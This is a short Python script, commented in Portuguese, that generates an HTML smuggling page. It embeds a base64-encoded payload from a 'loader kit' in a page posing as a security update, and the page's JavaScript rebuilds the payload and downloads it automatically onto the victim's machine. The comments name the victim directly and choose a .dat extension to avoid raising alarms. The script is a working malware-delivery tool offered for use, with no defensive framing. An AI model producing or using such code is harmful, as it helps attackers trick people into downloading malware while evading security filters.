import base64
import os

# 1. Caminho do arquivo Base64 gerado pelo Loader Kit
ARQUIVO_B64 = "/tmp/payload_b64.txt"

# 2. Nome do arquivo que a vítima vai baixar (extensão .dat para não dar alarme)
NOME_DOWNLOAD = "AtualizacaoSeguranca.dat"

# Verifica se o arquivo Base64 existe antes de tentar ler
if not os.path.exists(ARQUIVO_B64):
    print(f"[-] Erro: O arquivo {ARQUIVO_B64} não foi encontrado.")
    print(
        "[-] Gere ele primeiro rodando: base64 -w0 /tmp/build_loader/payload.enc > /tmp/payload_b64.txt"
    )
    exit(1)

# Lê o payload codificado
with open(ARQUIVO_B64, "r") as f:
    b64_payload = f.read().strip()

# Template HTML com JavaScript para reconstruir e baixar
html_template = f"""
<!DOCTYPE html>
<html>
<head><title>Atualização de Segurança</title></head>
<body>
    <h2>Baixando atualização...</h2>
    <p>Aguarde, o download iniciará automaticamente.</p>
    <script>
        var b64 = "{b64_payload}";
        var fname = "{NOME_DOWNLOAD}";
        var mtype = "application/octet-stream";
        
        var bytes = atob(b64);
        var arr = new Uint8Array(bytes.length);
        for (var i = 0; i < bytes.length; i++) arr[i] = bytes.charCodeAt(i);
        
        var blob = new Blob([arr], {{type: mtype}});
        var a = document.createElement("a");
        a.href = URL.createObjectURL(blob);
        a.download = fname;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
    </script>
</body>
</html>
"""

with open("smuggle.html", "w") as f:
    f.write(html_template)

print(f"[+] smuggle.html gerado com sucesso! Ele vai baixar o arquivo: {NOME_DOWNLOAD}")
